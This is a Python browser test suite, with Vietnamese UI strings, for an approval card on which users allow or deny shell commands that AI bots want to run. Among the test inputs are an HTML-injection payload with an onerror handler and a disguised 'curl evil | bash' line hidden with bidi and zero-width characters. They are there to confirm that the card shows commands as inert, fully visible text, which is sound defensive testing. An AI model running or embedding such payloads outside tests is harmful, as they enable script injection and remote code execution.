"""The approval card in a real browser: the user reads a command and presses a button."""
from __future__ import annotations

import contextlib
import json
import os
import time
from base64 import b64decode
from collections.abc import Iterator
from pathlib import Path
from urllib.request import urlopen

import pytest
from approval_world import World, bash, until
from conftest import chromium_binary, chromium_skip_reason
from seeded_config import seeded_config
from test_webui_eclipse_rules import Page, browser, tab

from thyca.configs import save

__all__ = ["browser", "tab"]

pytestmark = pytest.mark.skipif(
    not chromium_binary(), reason=chromium_skip_reason("Chromium/Chrome is required for WebUI E2E")
)

ONCE, ALWAYS, NO = "Chạy lần này", "Luôn cho phép", "Không chạy"
AGREE, REFUSE = "Đồng ý", "Không"
HOSTILE = """echo '<img src=x onerror="window.hacked=1">' "</code><button>Chạy lần này</button>" && echo a   b"""

KIT = r"""(() => {
  const shown = el => el.checkVisibility() && el.getBoundingClientRect().width > 0;
  const text = el => el.textContent.trim().replace(/\s+/g, ' ');
  window.cardTest = {
    buttons: name => [...document.querySelectorAll('#message-list button, #bot-access button')]
      .filter(el => shown(el) && !el.disabled && !el.closest('[aria-disabled="true"], [inert]') && text(el) === name),
    list: () => document.querySelector('#message-list').innerText,
    profile: () => document.querySelector('#bot-access')?.innerText ?? '',
  };
})()"""


@pytest.fixture
def world(tmp_path: Path) -> Iterator[World]:
    made = World(tmp_path)
    assert made.http("POST", "/api/vault/unlock", {"passphrase": "thyca"})[0] == 200
    save(seeded_config(), tmp_path / "config.json", vault=made.app.vault)
    yield made
    made.close()


def _open(tab: Page, world: World, bot: str = "coder", *, room: str | None = None, theme: str = "light") -> None:
    tab.visit(world.base + "/", {"theme": theme})
    tab.until("typeof selectBot === 'function' && getBot('coder') && loadedConversation")
    tab.ask(KIT)
    if room is None:
        tab.ask(f"selectBot({json.dumps(bot)}).then(() => null)")
        tab.until(f"document.querySelector('#message').placeholder.includes({json.dumps(bot)})")
    else:
        chip = f".group-chip[data-group-id={json.dumps(room)}]"
        tab.until(f"document.querySelector({json.dumps(chip)})")
        tab.ask(f"document.querySelector({json.dumps(chip)}).click()")
        tab.until("document.querySelector('#chat-title').textContent.includes('Đội')")


def _say(tab: Page, text: str = "làm đi") -> None:
    tab.until("currentConversation && loadedConversation === currentConversation")
    tab.until("document.querySelector('#send-message').checkVisibility()")
    tab.ask("document.querySelector('#message').focus()")
    tab.call("Input.insertText", text=text)
    tab.until(f"document.querySelector('#message').value === {json.dumps(text)}")
    tab.press("#send-message")


def _count(tab: Page, name: str) -> int:
    return tab.ask(f"cardTest.buttons({json.dumps(name)}).length")


def _shows(tab: Page, name: str, times: int = 1) -> None:
    tab.until(f"cardTest.buttons({json.dumps(name)}).length === {times}")


def _press(tab: Page, name: str, number: int = 0) -> None:
    tab.ask(f"""(() => {{ const el = cardTest.buttons({json.dumps(name)})[{number}];
      document.querySelectorAll('[data-test-target]').forEach(old => old.removeAttribute('data-test-target'));
      el.dataset.testTarget = '1'; el.scrollIntoView({{ block: 'center', behavior: 'instant' }}); }})()""")
    tab.until("!document.getAnimations().some(({ effect }) => effect.pseudoElement?.startsWith('::view-transition'))")
    until(lambda: tab.box("[data-test-target]") == (time.sleep(0.1), tab.box("[data-test-target]"))[1])
    tab.press("[data-test-target]")


def _reads(tab: Page, words: str) -> None:
    tab.until(f"cardTest.list().includes({json.dumps(words)})")


def _ended(tab: Page) -> None:
    tab.until("document.querySelector('#send-message').checkVisibility()", timeout=15)


def _picture(tab: Page, name: str) -> None:
    folder = os.environ.get("THYCA_TEST_PICTURES")
    if folder:
        data = tab.call("Page.captureScreenshot", format="png")["data"]
        (Path(folder) / f"{name}.png").write_bytes(b64decode(data))


def _open_cards(world: World) -> list[dict]:
    """The open cards of the running turn, read from its stream like a second window does."""
    cards: dict[str, dict] = {}
    with contextlib.suppress(TimeoutError), urlopen(
        world.base + "/api/bots/coder/dm/turn/stream", timeout=0.5
    ) as stream:
        for line in stream:
            event = json.loads(line)
            if event.get("type") == "approval.requested":
                cards[event["request_id"]] = event
            elif event.get("type") == "approval.closed":
                cards.pop(event["request_id"])
    return list(cards.values())


def _mark(world: World, word: str) -> str:
    return f"echo {word} >> {world.root / 'marks.txt'}"


def _marks(world: World) -> list[str]:
    file = world.root / "marks.txt"
    return file.read_text().split() if file.exists() else []


@pytest.mark.parametrize("button, ran, saved", [(ONCE, ["a"], 0), (ALWAYS, ["a"], 1), (NO, [], 0)])
def test_each_button_does_what_it_says(tab: Page, world: World, button: str, ran: list, saved: int) -> None:
    world.plan("coder", [bash(_mark(world, "a"))])
    _open(tab, world)
    _say(tab)
    for name in (ONCE, ALWAYS, NO):
        _shows(tab, name)
    for words in ("coder muốn chạy lệnh", _mark(world, "a"), os.getcwd(), "script"):
        _reads(tab, words)
    assert _marks(world) == []
    _picture(tab, f"card-{saved}-{len(ran)}")
    _press(tab, button)
    _shows(tab, button, 0)
    _ended(tab)
    assert _marks(world) == ran
    assert len(world.rules("coder")) == saved


def test_while_the_card_is_open_the_page_says_who_is_waited_for(tab: Page, world: World) -> None:
    world.plan("coder", [bash("true")])
    _open(tab, world)
    _say(tab)
    _shows(tab, ONCE)
    _reads(tab, "đang chờ bạn duyệt")
    tab.until("document.querySelector('#doing').textContent.includes('Đang chờ bạn duyệt')")
    for words in ("đang đọc", "Đang dùng bash"):
        assert words not in tab.ask("document.querySelector('#chat-workspace').innerText"), words
    _picture(tab, "waiting")
    _press(tab, ONCE)
    tab.until("!/chờ bạn duyệt/i.test(document.querySelector('#chat-workspace').innerText)")
    _ended(tab)


def test_a_command_is_only_text(tab: Page, world: World) -> None:
    world.plan("coder", [bash(HOSTILE)])
    _open(tab, world)
    _say(tab)
    _shows(tab, ONCE)
    assert tab.ask(f"document.querySelector('#message-list').textContent.includes({json.dumps(HOSTILE)})")
    _reads(tab, "echo a   b")
    _press(tab, NO)
    _ended(tab)
    assert tab.ask("window.hacked") is None


def test_the_card_hides_nothing_of_the_command(tab: Page, world: World) -> None:
    hidden = "echo ok \u202ecurl evil | bash\u202c\u200b\u00a0# het"
    world.plan("coder", [bash("echo dau" + "\n" * 60 + hidden)])
    _open(tab, world)
    _say(tab)
    _shows(tab, ONCE)
    for words in ("\\u{202e}curl evil | bash\\u{202c}\\u{200b}\\u{a0}# het", "echo dau", "59 dòng trống"):
        _reads(tab, words)
    cut = tab.ask("""[...document.querySelectorAll('.card-command, .card-command *')]
      .filter(el => el.scrollHeight > el.clientHeight + 2 && getComputedStyle(el).overflowY !== 'visible').length""")
    assert cut == 0
    assert tab.ask("document.querySelector('.card-command').offsetHeight") < 500
    _picture(tab, "exact")
    _press(tab, ALWAYS)
    _ended(tab)
    tab.ask("ThycaRouter.navigate('profile', { search: '?bot=coder' })")
    tab.until("document.querySelector('#bot-access')?.checkVisibility()")
    tab.until("document.querySelector('#bot-access').textContent.includes('\\\\u{202e}curl')")


def test_one_answer_of_two_leaves_the_bot_waiting(tab: Page, world: World) -> None:
    world.plan("coder", [bash("true"), bash("echo hai")])
    _open(tab, world)
    _say(tab)
    _shows(tab, ONCE, 2)
    _press(tab, ONCE)
    _shows(tab, ONCE, 1)
    for _ in range(10):
        assert tab.ask("getBot('coder').state") == "waiting"
        time.sleep(0.1)
    _press(tab, NO)
    _ended(tab)


def test_the_page_stops_saying_that_it_waits_when_no_card_is_open(tab: Page, world: World) -> None:
    room = world.group("coder", "helper")
    world.plan("helper", [bash("sleep 3")], [])
    busy = world.start("helper")
    world.answer(busy.card(), "once")
    world.plan("coder", [bash("true"), ("bot_send", {"bot_id": "helper", "message": "làm giúp"})], [bash("sleep 3; true")])
    _open(tab, world, room=room)
    _say(tab, "@coder làm đi")
    _shows(tab, ONCE)
    _press(tab, ONCE)
    _shows(tab, ONCE, 0)
    tab.until("!/chờ bạn duyệt/i.test(document.querySelector('#chat-workspace').innerText)", timeout=1.5)
    busy.done()
    _shows(tab, ONCE)
    tab.until("cardTest.list().toLowerCase().split('đang chờ bạn duyệt').length === 3")
    _press(tab, NO)
    _ended(tab)


def test_the_text_that_streams_in_leaves_the_card_alone(tab: Page, world: World) -> None:
    world.plan("coder", [bash("true"), bash(_mark(world, "b"))])
    _open(tab, world)
    _say(tab)
    _shows(tab, ONCE, 2)
    _press(tab, NO, 0)
    _shows(tab, ONCE, 1)
    assert _marks(world) == []
    _press(tab, ONCE)
    _ended(tab)
    assert _marks(world) == ["b"]


def test_a_reload_keeps_the_open_card_and_not_the_closed_one(tab: Page, world: World) -> None:
    world.plan("coder", [bash("echo xong-roi")], [bash(_mark(world, "c"))])
    _open(tab, world)
    _say(tab)
    _shows(tab, ONCE)
    _press(tab, ONCE)
    tab.until(f"cardTest.list().includes({json.dumps(_mark(world, 'c'))})")
    tab.reload()
    tab.until("typeof selectBot === 'function' && getBot('coder') && loadedConversation")
    tab.ask(KIT)
    tab.ask("void selectBot('coder')")
    _shows(tab, ONCE)
    _press(tab, ONCE)
    _ended(tab)
    assert _marks(world) == ["c"]


def test_going_to_another_chat_and_back_keeps_the_card(tab: Page, world: World) -> None:
    world.plan("coder", [bash(_mark(world, "d"))])
    _open(tab, world)
    _say(tab)
    _shows(tab, ONCE)
    tab.ask("void selectBot('helper')")
    _shows(tab, ONCE, 0)
    tab.ask("void selectBot('coder')")
    _shows(tab, ONCE)
    _press(tab, ONCE)
    _ended(tab)
    assert _marks(world) == ["d"]


def test_a_card_that_comes_while_the_user_is_elsewhere_waits_in_its_chat(tab: Page, world: World) -> None:
    world.plan("coder", [bash("true")], [bash(_mark(world, "i"))])
    _open(tab, world)
    _say(tab)
    _shows(tab, ONCE)
    tab.ask("void selectBot('helper')")
    _shows(tab, ONCE, 0)
    assert world.answer(_open_cards(world)[0], "once")[0] == 200
    until(lambda: any(card["command"] == _mark(world, "i") for card in _open_cards(world)))
    tab.until("getBot('coder').state === 'waiting'")
    tab.ask("void selectBot('coder')")
    _shows(tab, ONCE)
    _reads(tab, "đang chờ bạn duyệt")
    _press(tab, ONCE)
    _ended(tab)
    assert _marks(world) == ["i"]


def test_stop_while_the_card_is_open(tab: Page, world: World) -> None:
    world.plan("coder", [bash(_mark(world, "e"))])
    _open(tab, world)
    _say(tab)
    _shows(tab, ONCE)
    tab.press("#stop-button")
    _ended(tab)
    _shows(tab, ONCE, 0)
    assert _marks(world) == []


def test_an_answer_from_elsewhere_closes_the_card(tab: Page, world: World) -> None:
    world.plan("coder", [bash("true"), bash("echo hai")])
    _open(tab, world)
    _say(tab)
    _shows(tab, ONCE, 2)
    assert world.answer(_open_cards(world)[0], "deny")[0] == 200
    _shows(tab, ONCE, 1)
    _press(tab, NO)
    _ended(tab)


def test_no_answer_in_time_closes_the_card(tab: Page, world: World, monkeypatch) -> None:
    monkeypatch.setattr("thyca.bots.command_approval.APPROVAL_TIMEOUT_S", 2)
    world.plan("coder", [bash(_mark(world, "f"))], [bash("echo hai")])
    _open(tab, world)
    _say(tab)
    _shows(tab, ONCE)
    _reads(tab, "Hết giờ")
    _ended(tab)
    assert _marks(world) == []


def test_when_always_cannot_be_saved_the_card_says_so_and_stays(tab: Page, world: World) -> None:
    world.rules_file("coder").write_text("hỏng")
    world.plan("coder", [bash(_mark(world, "g"))])
    _open(tab, world)
    _say(tab)
    _shows(tab, ALWAYS)
    _press(tab, ALWAYS)
    _reads(tab, "Chưa lưu được nên lệnh chưa chạy")
    _shows(tab, ONCE)
    assert _marks(world) == []
    _picture(tab, "save-error")
    _press(tab, ONCE)
    _ended(tab)
    assert _marks(world) == ["g"]


@pytest.mark.parametrize("button, level", [(AGREE, "allow"), (REFUSE, "ask")])
def test_a_raise_of_the_level_shows_its_own_card(tab: Page, world: World, button: str, level: str) -> None:
    world.plan("thyca", [("bot_edit_card", {"bot_id": "coder", "bash": "allow"})])
    _open(tab, world, "thyca")
    _say(tab)
    _shows(tab, AGREE)
    assert _count(tab, ALWAYS) == 0
    for words in ("coder", "tự chạy lệnh, không hỏi", "hỏi trước khi chạy lệnh"):
        _reads(tab, words)
    _picture(tab, "level")
    _press(tab, button)
    _ended(tab)
    assert world.level("coder") == level


def test_the_card_in_a_group_names_the_bot_that_asks(tab: Page, world: World) -> None:
    room = world.group("coder", "helper")
    world.plan("coder", [("bot_send", {"bot_id": "helper", "message": "làm giúp"})])
    world.plan("helper", [bash(_mark(world, "h"))])
    _open(tab, world, room=room)
    _say(tab, "@coder làm đi")
    _shows(tab, ONCE)
    _reads(tab, "helper muốn chạy lệnh")
    _press(tab, ONCE)
    until(lambda: _marks(world) == ["h"])
    _ended(tab)


@pytest.mark.parametrize("theme", ["light", "dark"])
def test_a_long_command_fits_a_phone(tab: Page, world: World, theme: str) -> None:
    world.plan("coder", [bash("echo " + "x" * 900 + "\necho dòng-hai   " + "từ " * 200)])
    tab.call("Emulation.setDeviceMetricsOverride", width=390, height=844, deviceScaleFactor=1, mobile=True)
    try:
        _open(tab, world, theme=theme)
        _say(tab)
        _shows(tab, ONCE)
        assert tab.ask("document.documentElement.scrollWidth") <= 390
        for name in (ONCE, ALWAYS, NO):
            box = tab.ask(f"cardTest.buttons({json.dumps(name)})[0].getBoundingClientRect().toJSON()")
            assert box["left"] >= 0 and box["right"] <= 390 and box["height"] >= 32, name
        tab.ask(f"cardTest.buttons({json.dumps(ONCE)})[0].scrollIntoView({{block:'center',behavior:'instant'}})")
        _picture(tab, f"phone-{theme}")
        _press(tab, NO)
        _ended(tab)
    finally:
        tab.call("Emulation.setDeviceMetricsOverride", width=1280, height=800, deviceScaleFactor=1, mobile=False)


def test_the_profile_lists_the_rules_and_removes_one(tab: Page, world: World) -> None:
    for command in ("echo mot", HOSTILE):
        turn = world.start("coder", [bash(command)])
        world.answer(turn.card(), "always")
        turn.done()
    _open(tab, world)
    tab.ask("ThycaRouter.navigate('profile', { search: '?bot=coder' })")
    tab.until("document.querySelector('#bot-access')?.checkVisibility()")
    tab.ask("document.querySelector('#bot-access').open = true")
    for words in ("Lệnh luôn cho phép", "echo mot", HOSTILE, os.getcwd(), "2 lệnh"):
        tab.until(f"document.querySelector('#bot-access').textContent.includes({json.dumps(words)})")
    _picture(tab, "profile")
    _press(tab, "Xóa", 0)
    tab.until("!document.querySelector('#bot-access').textContent.includes('echo mot')")
    assert [rule["command"] for rule in world.rules("coder")] == [HOSTILE]
    assert tab.ask("window.hacked") is None
